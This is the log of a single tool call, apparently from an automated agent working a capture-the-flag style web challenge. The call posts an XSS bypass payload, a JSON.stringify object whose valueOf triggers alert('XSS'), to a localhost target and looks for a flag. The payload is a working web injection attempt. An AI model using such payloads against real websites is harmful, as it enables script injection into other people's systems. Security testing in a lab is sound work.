# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~5s, success if response contains flag or differs from baseline TypeError","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"content-type":"application/x-www-form-urlencoded","keyword":"XSS","method":"POST","post-params":"solution=JSON.stringify({valueOf:()=\u003e{alert('XSS');return 'XSS'}})","redirect-times":3,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:32824/page"},"identifier":"ssjs_json_valueof_bypass","next_movements":[{"id":"ssjs_symbol_tostringtag_test","op":"done"}]}
```

